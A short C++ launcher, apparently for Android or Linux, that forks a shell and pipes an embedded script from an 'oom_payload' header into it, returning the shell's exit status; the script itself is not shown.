#include "oom_payload.hpp"
#include <cerrno>
#include <csignal>
#include <sys/wait.h>
#include <unistd.h>
#include <vector>

int main(int argc, char** argv) {
    int channel[2];
    if (::pipe(channel) != 0) return 1;
    pid_t child = ::fork();
    if (child < 0) { ::close(channel[0]); ::close(channel[1]); return 1; }
    if (child == 0) {
        ::close(channel[1]);
        if (::dup2(channel[0], STDIN_FILENO) < 0) _exit(1);
        if (channel[0] != STDIN_FILENO) ::close(channel[0]);
        std::vector<char*> args{const_cast<char*>("sh"), const_cast<char*>("-s"), const_cast<char*>("--")};
        for (int i = 1; i < argc; ++i) args.push_back(argv[i]);
        args.push_back(nullptr);
        ::execv("/system/bin/sh", args.data());
        ::execv("/bin/sh", args.data());
        _exit(127);
    }
    ::close(channel[0]);
    
    ::signal(SIGPIPE, SIG_IGN);
    const char* data = rairin_oom::script;
    size_t remaining = sizeof(rairin_oom::script) - 1;
    bool failed = false;
    while (remaining) {
        ssize_t n = ::write(channel[1], data, remaining);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) { failed = true; break; }
        data += n; remaining -= static_cast<size_t>(n);
    }
    ::close(channel[1]);
    int status = 0;
    while (::waitpid(child, &status, 0) < 0) if (errno != EINTR) return 1;
    return failed || !WIFEXITED(status) ? 1 : WEXITSTATUS(status);
}
